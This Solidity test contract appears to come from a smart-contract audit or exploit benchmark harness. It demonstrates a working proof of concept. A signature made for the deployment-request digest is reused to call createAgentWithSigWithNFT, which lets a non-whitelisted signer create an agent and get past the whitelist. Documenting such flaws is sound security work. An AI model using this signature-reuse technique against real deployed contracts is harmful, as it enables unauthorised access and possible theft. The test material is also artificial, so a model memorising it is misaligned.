// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");

        bytes32 pid = keccak256("crossFunctionSigReuseProject");
        string memory proposal = "base64Proposal";
        string memory url = "serverURL";
        address worker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid, proposal, worker, url, sig, 1
        );
        bool ok = _bypass("nonWhitelistedCreatesAgentViaSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(signer);
        assertTrue(requestID != bytes32(0), "agent not created for non-whitelisted signer");
    }
}
